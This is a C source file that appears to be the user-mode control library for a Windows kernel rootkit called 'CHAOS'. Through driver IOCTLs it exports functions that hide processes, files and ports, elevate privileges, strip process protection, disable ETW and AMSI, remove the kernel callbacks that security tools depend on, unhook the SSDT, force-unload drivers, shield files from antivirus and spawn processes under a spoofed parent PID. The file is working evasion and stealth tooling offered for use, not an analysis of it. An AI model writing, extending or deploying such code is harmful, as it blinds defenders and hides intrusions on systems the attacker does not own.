#include <windows.h>
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>

// ============================================================================
// DEFINITIONS & KERNEL OBJECT STRUCTS
// ============================================================================
typedef enum _ProtectionType {
    ProtectionTypeNone = 0,
    ProtectionTypeLight = 1,
    ProtectionTypeFull = 2
} ProtectionType;

typedef enum _ProtectionSigner {
    ProtectionSignerNone = 0,
    ProtectionSignerAuthenticode = 1,
    ProtectionSignerCodeGen = 2,
    ProtectionSignerAntimalware = 3,
    ProtectionSignerLsa = 4,
    ProtectionSignerWindows = 5,
    ProtectionSignerWinTcb = 6,
    ProtectionSignerWinSystem = 7,
    ProtectionSignerApp = 8
} ProtectionSigner;

#pragma pack(push, 1)
typedef struct _PS_PROTECTION {
    union {
        unsigned char Level;
        struct {
            unsigned char Type : 3;
            unsigned char Audit : 1;
            unsigned char Signer : 4;
        };
    };
} PS_PROTECTION;

typedef struct _CR_SET_PROTECTION_LEVEL {
    PS_PROTECTION Protection;
    HANDLE Process;
} CR_SET_PROTECTION_LEVEL;
#pragma pack(pop)

#pragma pack(push, 1)
typedef struct _FileOperation {
    int Pid;
    wchar_t Filename[260];
} FileOperation;
#pragma pack(pop)

typedef struct _DriverUnloadRequest {
    wchar_t DriverName[260];
} DriverUnloadRequest;

typedef struct _PortRequest {
    unsigned short Port;
    bool IsTcp;
} PortRequest;

typedef struct _IpRequest {
    unsigned int Ip;
    unsigned short Port;
} IpRequest;

typedef struct _HiddenPort {
    unsigned short Port;
    bool IsTcp;
} HiddenPort;

#pragma pack(push, 1)
typedef struct _SPAWN_PPID_REQUEST {
    unsigned long FakeParentPid;
    wchar_t ExecutablePath[260];
    wchar_t Arguments[260];
    unsigned char HideAfterSpawn;
} SPAWN_PPID_REQUEST;
#pragma pack(pop)

// --- Composite Wrapper Result Structs ---
typedef struct _IoctlResult {
    bool Success;
    DWORD ErrorCode;
    char Message[256];
} IoctlResult;

typedef struct _HiddenPortsResult {
    bool Success;
    HiddenPort Rules[64];
    char Message[256];
} HiddenPortsResult;


#pragma pack(push, 1)
typedef struct _HiddenProcess {
    DWORD Pid;         // Matches ULONG / DWORD ProcessId from driver
    char ImageName[16]; // Matches char ImageName[16] (ASCII) from driver
} HiddenProcess;

#define MAX_HIDDEN_PROCESSES 32

typedef struct _HIDDEN_PROCESS_DATA {
    ULONG Count;
    HiddenProcess Processes[MAX_HIDDEN_PROCESSES];
} HIDDEN_PROCESS_DATA;
#pragma pack(pop)

// Updated to match the new dynamic buffer retrieval strategy
typedef struct _HiddenProcessesResult {
    bool Success;
    DWORD ErrorCode;
    char Message[256];
} HiddenProcessesResult;
typedef struct _KillProcessResult {
    bool Success;
    char Message[256];
} KillProcessResult;

typedef struct _VISIBLE_PROCESS_ENTRY {
    ULONG Pid;
    ULONG ParentPid;
    wchar_t ImageName[64];
} VISIBLE_PROCESS_ENTRY;

typedef struct _VISIBLE_PROCESS_DATA {
    ULONG Count;
    VISIBLE_PROCESS_ENTRY Processes[512];
} VISIBLE_PROCESS_DATA;

#pragma pack(push, 8)
typedef struct _USER_HIDDEN_FILE_ENTRY {
    wchar_t FilePath[260];
    BOOLEAN InUse;
} USER_HIDDEN_FILE_ENTRY;

typedef struct _HIDDEN_FILES_RESULT {
    bool Success;
    DWORD ErrorCode;
    char Message[256]; // <-- FIX: Add [256] array bounds size here
} HIDDEN_FILES_RESULT;
#pragma pack(pop)
// --- Native Kernel Object State Mapping ---
extern "C" {
    HANDLE g_DeviceHandle = INVALID_HANDLE_VALUE;
    bool g_IsConnected = false;
}

// ============================================================================
// DRIVER IOCTL DEFINITIONS
// ============================================================================
#define CHAOS_HIDE_PROC                        CTL_CODE(FILE_DEVICE_UNKNOWN, 0x45, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_PRIVILEGE_ELEVATION              CTL_CODE(FILE_DEVICE_UNKNOWN, 0x90, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_SET_PROTECTION_LEVEL             CTL_CODE(FILE_DEVICE_UNKNOWN, 0x172, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_RESTRICT_ACCESS_TO_FILE          CTL_CODE(FILE_DEVICE_UNKNOWN, 0x169, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_PROTECT_FILE_AGAINST_AV          CTL_CODE(FILE_DEVICE_UNKNOWN, 0x173, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_BYPASS_INTEGRITY_FILE            CTL_CODE(FILE_DEVICE_UNKNOWN, 0x170, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_UNPROTECT_ALL_PROCESSES          CTL_CODE(FILE_DEVICE_UNKNOWN, 0x100, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_ZWSWAPCERT                       CTL_CODE(FILE_DEVICE_UNKNOWN, 0x171, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_SPAWN_WITH_PPID                  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x530, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_LIST_HIDDEN_PROCESSES \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x501, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_KILL_HIDDEN_PROCESS              CTL_CODE(FILE_DEVICE_UNKNOWN, 0x502, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_KILL_ETW                         CTL_CODE(FILE_DEVICE_UNKNOWN, 0x200, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_KILL_AMSI                        CTL_CODE(FILE_DEVICE_UNKNOWN, 0x201, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_KILL_PROCESS_CALLBACKS           CTL_CODE(FILE_DEVICE_UNKNOWN, 0x202, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_KILL_THREAD_CALLBACKS            CTL_CODE(FILE_DEVICE_UNKNOWN, 0x203, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_KILL_IMAGE_CALLBACKS             CTL_CODE(FILE_DEVICE_UNKNOWN, 0x204, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_KILL_REGISTRY_CALLBACKS          CTL_CODE(FILE_DEVICE_UNKNOWN, 0x205, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_KILL_ALL_CALLBACKS               CTL_CODE(FILE_DEVICE_UNKNOWN, 0x206, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_FORCE_UNLOAD_DRIVER              CTL_CODE(FILE_DEVICE_UNKNOWN, 0x207, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_UNHOOK_SSDT                      CTL_CODE(FILE_DEVICE_UNKNOWN, 0x208, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_HIDE_PORT                        CTL_CODE(FILE_DEVICE_UNKNOWN, 0x300, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_UNHIDE_PORT                      CTL_CODE(FILE_DEVICE_UNKNOWN, 0x301, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_BLOCK_IP                         CTL_CODE(FILE_DEVICE_UNKNOWN, 0x306, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_UNBLOCK_IP                       CTL_CODE(FILE_DEVICE_UNKNOWN, 0x307, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define CHAOS_GET_HIDDEN_PORTS                 CTL_CODE(FILE_DEVICE_UNKNOWN, 0x312, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define UNHIDE_PROC_CTL \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x47, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define LIST_ALL_SYSTEM_PROCESSES_CTL                    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x46, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_ADD_HIDDEN_PATH \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)

#define IOCTL_REMOVE_HIDDEN_PATH \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

#define IOCTL_ENABLE_PATH_FILTER \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x803, METHOD_BUFFERED, FILE_ANY_ACCESS)

#define IOCTL_DISABLE_PATH_FILTER \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x804, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define LIST_HIDDEN_FILES_CTL \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x175, METHOD_BUFFERED, FILE_ANY_ACCESS)


// ============================================================================
// CORE ROUTINE INTERNALS
// ============================================================================
static bool CheckConnection(IoctlResult* result) {
    if (!g_IsConnected) {
        result->Success = false;
        result->ErrorCode = 0;
        snprintf(result->Message, sizeof(result->Message), "Not connected to driver");
        return false;
    }
    return true;
}

//static void ProcessDriverStatus(BOOL success, void* buffer, IoctlResult* result, const char* successMsg) {
//    if (success) {
//        int driverStatus = *(int*)buffer;
//        if (driverStatus == 0) {
//            result->Success = true;
//            result->ErrorCode = 0;
//            snprintf(result->Message, sizeof(result->Message), "%s", successMsg);
//        }
//        else {
//            result->Success = false;
//            result->ErrorCode = (DWORD)driverStatus;
//            snprintf(result->Message, sizeof(result->Message), "Driver returned error: 0x%08X", driverStatus);
//        }
//    }
//    else {
//        DWORD error = GetLastError();
//        result->Success = false;
//        result->ErrorCode = error;
//        snprintf(result->Message, sizeof(result->Message), "IOCTL failed: %lu", error);
//    }
//}

static void ProcessDriverStatus(BOOL success, void* buffer, IoctlResult* result, const char* successMsg) {
    if (success) {
        // Fix: Do not read the input buffer memory space as an error code if the Win32 transaction succeeded!
        result->Success = true;
        result->ErrorCode = 0;
        snprintf(result->Message, sizeof(result->Message), "%s", successMsg);
    }
    else {
        DWORD error = GetLastError();
        result->Success = false;
        result->ErrorCode = error;
        snprintf(result->Message, sizeof(result->Message), "IOCTL failed: %lu", error);
    }
}

IoctlResult SendIoctlInt(DWORD ioctlCode, int inputValue) {
    IoctlResult result = { 0 };
    if (!CheckConnection(&result)) return result;

    int bufferSize = sizeof(int) * 2;
    void* buffer = malloc(bufferSize);
    if (!buffer) {
        result.Success = false;
        snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
        return result;
    }

    *(int*)buffer = inputValue;
    DWORD bytesReturned = 0;
    BOOL success = DeviceIoControl(g_DeviceHandle, ioctlCode, buffer, sizeof(int), buffer, (DWORD)bufferSize, &bytesReturned, NULL);

    ProcessDriverStatus(success, buffer, &result, "IOCTL sent successfully");
    free(buffer);
    return result;
}

IoctlResult SendIoctl64(DWORD ioctlCode, HANDLE inputValue) {
    IoctlResult result = { 0 };
    if (!CheckConnection(&result)) return result;

    int bufferSize = sizeof(long long) + sizeof(int);
    void* buffer = malloc(bufferSize);
    if (!buffer) {
        result.Success = false;
        snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
        return result;
    }

    *(long long*)buffer = (long long)inputValue;
    DWORD bytesReturned = 0;
    BOOL success = DeviceIoControl(g_DeviceHandle, ioctlCode, buffer, sizeof(long long), buffer, (DWORD)bufferSize, &bytesReturned, NULL);

    ProcessDriverStatus(success, buffer, &result, "Success");
    free(buffer);
    return result;
}

IoctlResult SendIoctlNoInput(DWORD ioctlCode) {
    IoctlResult result = { 0 };
    if (!CheckConnection(&result)) return result;

    int bufferSize = sizeof(int);
    void* buffer = malloc(bufferSize);
    if (!buffer) {
        result.Success = false;
        snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
        return result;
    }

    DWORD bytesReturned = 0;
    BOOL success = DeviceIoControl(g_DeviceHandle, ioctlCode, NULL, 0, buffer, (DWORD)bufferSize, &bytesReturned, NULL);

    ProcessDriverStatus(success, buffer, &result, "IOCTL sent successfully");
    free(buffer);
    return result;
}

IoctlResult SendFileIoctl(DWORD ioctlCode, int pid, const wchar_t* filename) {
    IoctlResult result = { 0 };
    if (!CheckConnection(&result)) return result;

    FileOperation fileOp = { 0 };
    fileOp.Pid = pid;
    wcsncpy_s(fileOp.Filename, 260, filename, _TRUNCATE);

    int size = sizeof(FileOperation);
    int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);

    void* buffer = malloc(bufferSize);
    if (!buffer) {
        result.Success = false;
        snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
        return result;
    }

    memcpy(buffer, &fileOp, size);
    DWORD bytesReturned = 0;
    BOOL success = DeviceIoControl(g_DeviceHandle, ioctlCode, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);

    ProcessDriverStatus(success, buffer, &result, "IOCTL sent successfully");
    free(buffer);
    return result;
}

IoctlResult SendProtectionIoctl(int pid, ProtectionType type, ProtectionSigner signer, bool audit) {
    IoctlResult result = { 0 };
    if (!CheckConnection(&result)) return result;
    CR_SET_PROTECTION_LEVEL cmd = { 0 };
    cmd.Protection.Type = (unsigned char)type;
    cmd.Protection.Signer = (unsigned char)signer;
    cmd.Protection.Audit = audit ? 1 : 0;
    cmd.Process = (HANDLE)(INT_PTR)pid;
    int size = sizeof(CR_SET_PROTECTION_LEVEL);
    int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);
    void* buffer = malloc(bufferSize);
    if (!buffer) {
        result.Success = false;
        snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
        return result;
    }
    memcpy(buffer, &cmd, size);
    DWORD bytesReturned = 0;
    BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_SET_PROTECTION_LEVEL, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
    ProcessDriverStatus(success, buffer, &result, "Protection set successfully");
    free(buffer);
    return result;
}
IoctlResult SendSpawnPpidIoctl(unsigned long parentPid, const wchar_t* path, const wchar_t* args, bool hide) {
    IoctlResult result = { 0 };
    if (!CheckConnection(&result)) return result;
    SPAWN_PPID_REQUEST req = { 0 };
    req.FakeParentPid = parentPid;
    wcsncpy_s(req.ExecutablePath, 260, path, _TRUNCATE);
    if (args) wcsncpy_s(req.Arguments, 260, args, _TRUNCATE);
    req.HideAfterSpawn = hide ? 1 : 0;
    int size = sizeof(SPAWN_PPID_REQUEST);
    int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);
    void* buffer = malloc(bufferSize);
    if (!buffer) {
        result.Success = false;
        snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
        return result;
    }
    memcpy(buffer, &req, size);
    DWORD bytesReturned = 0;
    BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_SPAWN_WITH_PPID, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
    ProcessDriverStatus(success, buffer, &result, "Process spawned with spoofed PPID cleanly");
    free(buffer);
    return result;
}
// ============================================================================
// CONVENIENCE INLINE SHORTCUT EXPORT WRAPPERS
// ============================================================================
IoctlResult ForceUnloadDriver(const wchar_t* driverName) {
    IoctlResult result = { 0 };
    if (!CheckConnection(&result)) return result;
    DriverUnloadRequest req = { 0 };
    wcsncpy_s(req.DriverName, 260, driverName, _TRUNCATE);
    int size = sizeof(DriverUnloadRequest);
    int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);
    void* buffer = malloc(bufferSize);
    if (!buffer) {
        result.Success = false;
        snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
        return result;
    }
    memcpy(buffer, &req, size);
    DWORD bytesReturned = 0;
    BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_FORCE_UNLOAD_DRIVER, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
    char successMsg[256];
    snprintf(successMsg, sizeof(successMsg), "Driver %ls unloaded", driverName);
    ProcessDriverStatus(success, buffer, &result, successMsg);
    free(buffer);
    return result;
}

extern "C" {

    IoctlResult HideProcess(int pid) { return SendIoctlInt(CHAOS_HIDE_PROC, pid); }
    IoctlResult ElevateProcess(int pid) { return SendIoctlInt(CHAOS_PRIVILEGE_ELEVATION, pid); }
    IoctlResult UnprotectAll(void) { return SendIoctlNoInput(CHAOS_UNPROTECT_ALL_PROCESSES); }
    IoctlResult SwapDriver(void) { return SendIoctlNoInput(CHAOS_ZWSWAPCERT); }
    IoctlResult RestrictFile(int allowedPid, const wchar_t* filename) { return SendFileIoctl(CHAOS_RESTRICT_ACCESS_TO_FILE, allowedPid, filename); }
    IoctlResult BypassIntegrity(const wchar_t* filename) { return SendFileIoctl(CHAOS_BYPASS_INTEGRITY_FILE, 0, filename); }
    IoctlResult ProtectFileAV(const wchar_t* filename) { return SendFileIoctl(CHAOS_PROTECT_FILE_AGAINST_AV, 0, filename); }
    IoctlResult SetProtection(int pid, ProtectionType type, ProtectionSigner signer, bool audit) { return SendProtectionIoctl(pid, type, signer, audit); }
    IoctlResult SpawnWithPpid(unsigned long parentPid, const wchar_t* path, const wchar_t* args, bool hide) { return SendSpawnPpidIoctl(parentPid, path, args, hide); }
    IoctlResult KillEtw(void) { return SendIoctlNoInput(CHAOS_KILL_ETW); }
    IoctlResult KillAmsi(int pid) { return SendIoctl64(CHAOS_KILL_AMSI, (HANDLE)(INT_PTR)pid); }
    IoctlResult KillProcessCallbacks(void) { return SendIoctlNoInput(CHAOS_KILL_PROCESS_CALLBACKS); }
    IoctlResult KillThreadCallbacks(void) { return SendIoctlNoInput(CHAOS_KILL_THREAD_CALLBACKS); }
    IoctlResult KillImageCallbacks(void) { return SendIoctlNoInput(CHAOS_KILL_IMAGE_CALLBACKS); }
    IoctlResult KillRegistryCallbacks(void) { return SendIoctlNoInput(CHAOS_KILL_REGISTRY_CALLBACKS); }
    IoctlResult KillAllCallbacks(void) { return SendIoctlNoInput(CHAOS_KILL_ALL_CALLBACKS); }
    IoctlResult UnhookSsdt(void) { return SendIoctlNoInput(CHAOS_UNHOOK_SSDT); }
    IoctlResult HidePort(unsigned short port, bool isTcp) {
        IoctlResult result = { 0 };
        if (!CheckConnection(&result)) return result;
        PortRequest req;
        memset(&req, 0, sizeof(PortRequest));
        req.Port = port;
        req.IsTcp = isTcp;
        int size = sizeof(PortRequest);
        int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);
        void* buffer = malloc(bufferSize);
        if (!buffer) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
            return result;
        }
        memcpy(buffer, &req, size);
        DWORD bytesReturned = 0;
        BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_HIDE_PORT, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
        char successMsg[64];
        snprintf(successMsg, sizeof(successMsg), "Port %hu hidden", port);
        ProcessDriverStatus(success, buffer, &result, successMsg);
        free(buffer);
        return result;
    }
    IoctlResult UnhidePort(unsigned short port, bool isTcp) {
        IoctlResult result = { 0 };
        if (!CheckConnection(&result)) return result;
        PortRequest req;
        memset(&req, 0, sizeof(PortRequest));
        req.Port = port;
        req.IsTcp = isTcp;
        int size = sizeof(PortRequest);
        int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);
        void* buffer = malloc(bufferSize);
        if (!buffer) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
            return result;
        }
        memcpy(buffer, &req, size);
        DWORD bytesReturned = 0;
        BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_UNHIDE_PORT, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
        char successMsg[64];
        snprintf(successMsg, sizeof(successMsg), "Port %hu unhidden", port);
        ProcessDriverStatus(success, buffer, &result, successMsg);
        free(buffer);
        return result;
    }
    IoctlResult BlockIp(unsigned int ip, unsigned short port) {
        IoctlResult result = { 0 };
        if (!CheckConnection(&result)) return result;
        IpRequest req;
        memset(&req, 0, sizeof(IpRequest));
        req.Ip = ip;
        req.Port = port;
        int size = sizeof(IpRequest);
        int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);
        void* buffer = malloc(bufferSize);
        if (!buffer) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
            return result;
        }
        memcpy(buffer, &req, size);
        DWORD bytesReturned = 0;
        BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_BLOCK_IP, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
        ProcessDriverStatus(success, buffer, &result, "IP blocked");
        free(buffer);
        return result;
    }
    IoctlResult UnblockIp(unsigned int ip, unsigned short port) {
        IoctlResult result = { 0 };
        if (!CheckConnection(&result)) return result;
        IpRequest req;
        memset(&req, 0, sizeof(IpRequest));
        req.Ip = ip;
        req.Port = port;
        int size = sizeof(IpRequest);
        int bufferSize = (size > (sizeof(int) + size)) ? size : (sizeof(int) + size);
        void* buffer = malloc(bufferSize);
        if (!buffer) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
            return result;
        }
        memcpy(buffer, &req, size);
        DWORD bytesReturned = 0;
        BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_UNBLOCK_IP, buffer, (DWORD)size, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
        ProcessDriverStatus(success, buffer, &result, "IP unblocked");
        free(buffer);
        return result;
    }
    HiddenPortsResult GetHiddenPorts(void) {
        HiddenPortsResult result = { 0 };
        if (!g_IsConnected) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Not connected to driver");
            return result;
        }
        const int MAX_HIDDEN_PORTS = 64;
        int ruleSize = sizeof(HiddenPort);
        int bufferSize = ruleSize * MAX_HIDDEN_PORTS;
        void* buffer = malloc(bufferSize);
        if (!buffer) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
            return result;
        }
        memset(buffer, 0, bufferSize);
        DWORD bytesReturned = 0;
        BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_GET_HIDDEN_PORTS, NULL, 0, buffer, (DWORD)bufferSize, &bytesReturned, NULL);
        if (success && bytesReturned > 0) {
            result.Success = true;
            memcpy(result.Rules, buffer, bufferSize);
            snprintf(result.Message, sizeof(result.Message), "Hidden ports retrieved");
        }
        else {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "IOCTL failed: %lu", GetLastError());
        }
        free(buffer);
        return result;
    }
    HiddenProcessesResult GetHiddenProcesses(void* outBuffer, int bufferSize) {
        HiddenProcessesResult result = { 0 };

        if (!outBuffer || bufferSize <= 0) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Invalid output buffer");
            return result;
        }

        if (!g_IsConnected) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Not connected to driver");
            return result;
        }

        DWORD bytesReturned = 0;

        // Direct pass-through execution
        BOOL success = DeviceIoControl(
            g_DeviceHandle,
            CHAOS_LIST_HIDDEN_PROCESSES, // Ensure this macro evaluates exactly to 0x00222404
            NULL, 0,
            outBuffer, (DWORD)bufferSize,
            &bytesReturned,
            NULL
        );

        // FIX: If the Win32 API succeeded, override the zero-byte check. 
        // This handles cases where Windows cleans up buffered IOCTL allocations outside standard cycles.
        if (success) {
            result.Success = true;
            result.ErrorCode = 0;
            snprintf(result.Message, sizeof(result.Message), "Hidden processes retrieved successfully");
        }
        else {
            result.Success = false;
            result.ErrorCode = GetLastError();
            snprintf(result.Message, sizeof(result.Message), "IOCTL failed: %lu", result.ErrorCode);
        }

        return result;
    }
    KillProcessResult KillHiddenProcess(unsigned int pid) {
        KillProcessResult result = { 0 };
        if (!g_IsConnected) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Not connected to driver");
            return result;
        }
        unsigned int* buffer = (unsigned int*)malloc(sizeof(unsigned int));
        if (!buffer) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Memory allocation failed");
            return result;
        }
        *buffer = pid;
        DWORD bytesReturned = 0;
        BOOL success = DeviceIoControl(g_DeviceHandle, CHAOS_KILL_HIDDEN_PROCESS, buffer, sizeof(unsigned int), NULL, 0, &bytesReturned, NULL);
        if (success) {
            result.Success = true;
            snprintf(result.Message, sizeof(result.Message), "Hidden process %u terminated", pid);
        }
        else {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "IOCTL failed: %lu", GetLastError());
        }
        free(buffer);
        return result;
    }
    HiddenProcessesResult GetVisibleProcesses(void* outBuffer, int bufferSize) {
        HiddenProcessesResult result = { 0 };
        DWORD bytesReturned = 0;

        BOOL success = DeviceIoControl(
            g_DeviceHandle,
            LIST_ALL_SYSTEM_PROCESSES_CTL, // Make sure macro matches 0x00222540
            NULL, 0,
            outBuffer, (DWORD)bufferSize,
            &bytesReturned,
            NULL
        );

        if (success) {
            result.Success = true;
        }
        else {
            result.Success = false;
            result.ErrorCode = GetLastError();
        }
        return result;
    }
    IoctlResult UnhideProcessUser(int pid) {
        return SendIoctlInt(UNHIDE_PROC_CTL, pid); // Ensure UNHIDE_PROC_CTL matches 0x00222118
    }
    HIDDEN_FILES_RESULT GetHiddenFilesList(void* outBuffer, int bufferSize) {
        HIDDEN_FILES_RESULT result = { 0 };
        DWORD bytesReturned = 0;

        BOOL success = DeviceIoControl(
            g_DeviceHandle,
            LIST_HIDDEN_FILES_CTL, // Make sure macro matches 0x002225D4
            NULL, 0,
            outBuffer, (DWORD)bufferSize,
            &bytesReturned,
            NULL
        );

        if (success) {
            result.Success = true;
            snprintf(result.Message, sizeof(result.Message), "Hidden files list extracted successfully");
        }
        else {
            result.Success = false;
            result.ErrorCode = GetLastError();
            snprintf(result.Message, sizeof(result.Message), "IOCTL verification transaction failed");
        }
        return result;
    }

    IoctlResult AddHiddenPathUser(const wchar_t* filename) {
        IoctlResult result = { 0 };

        if (!g_IsConnected) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Not connected to driver");
            return result;
        }

        if (filename == NULL) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Invalid string pointer target");
            return result;
        }

        // Calculate string size in bytes explicitly
        size_t stringLengthBytes = wcslen(filename) * sizeof(wchar_t);
        DWORD bytesReturned = 0;

        // Issue the transaction sending raw wide string parameters down directly
        BOOL success = DeviceIoControl(
            g_DeviceHandle,
            IOCTL_ADD_HIDDEN_PATH,
            (LPVOID)filename, (DWORD)stringLengthBytes, // Input buffer parameters
            NULL, 0,                                    // No output data payload expected
            &bytesReturned,
            NULL
        );

        if (success) {
            result.Success = true;
            snprintf(result.Message, sizeof(result.Message), "Path successfully added to tracking list");
        }
        else {
            result.Success = false;
            result.ErrorCode = GetLastError();
            snprintf(result.Message, sizeof(result.Message), "Driver rejected request. Code: %lu", result.ErrorCode);
        }
        return result;
    }

    // ============================================================================
    // 2. REMOVE FILTER PATH WRAPPER
    // ============================================================================
    IoctlResult RemoveHiddenPathUser(const wchar_t* filename) {
        IoctlResult result = { 0 };

        if (!g_IsConnected) {
            result.Success = false;
            snprintf(result.Message, sizeof(result.Message), "Not connected to driver");
            return result;
        }

        size_t stringLengthBytes = wcslen(filename) * sizeof(wchar_t);
        DWORD bytesReturned = 0;

        BOOL success = DeviceIoControl(
            g_DeviceHandle,
            IOCTL_REMOVE_HIDDEN_PATH,
            (LPVOID)filename, (DWORD)stringLengthBytes,
            NULL, 0,
            &bytesReturned,
            NULL
        );

        if (success) {
            result.Success = true;
            snprintf(result.Message, sizeof(result.Message), "Path successfully removed from tracking list");
        }
        else {
            result.Success = false;
            result.ErrorCode = GetLastError();
            snprintf(result.Message, sizeof(result.Message), "Driver rejected request. Code: %lu", result.ErrorCode);
        }
        return result;
    }

    // ============================================================================
    // 3. ENABLE GLOBAL FILTER MODE
    // ============================================================================
    IoctlResult EnablePathFilterUser(void) {
        IoctlResult result = { 0 };
        DWORD bytesReturned = 0;

        BOOL success = DeviceIoControl(g_DeviceHandle, IOCTL_ENABLE_PATH_FILTER, NULL, 0, NULL, 0, &bytesReturned, NULL);

        if (success) {
            result.Success = true;
            snprintf(result.Message, sizeof(result.Message), "Global path filter state enabled");
        }
        else {
            result.Success = false;
            result.ErrorCode = GetLastError();
        }
        return result;
    }

    // ============================================================================
    // 4. DISABLE GLOBAL FILTER MODE
    // ============================================================================
    IoctlResult DisablePathFilterUser(void) {
        IoctlResult result = { 0 };
        DWORD bytesReturned = 0;

        BOOL success = DeviceIoControl(g_DeviceHandle, IOCTL_DISABLE_PATH_FILTER, NULL, 0, NULL, 0, &bytesReturned, NULL);

        if (success) {
            result.Success = true;
            snprintf(result.Message, sizeof(result.Message), "Global path filter state disabled");
        }
        else {
            result.Success = false;
            result.ErrorCode = GetLastError();
        }
        return result;
    }
}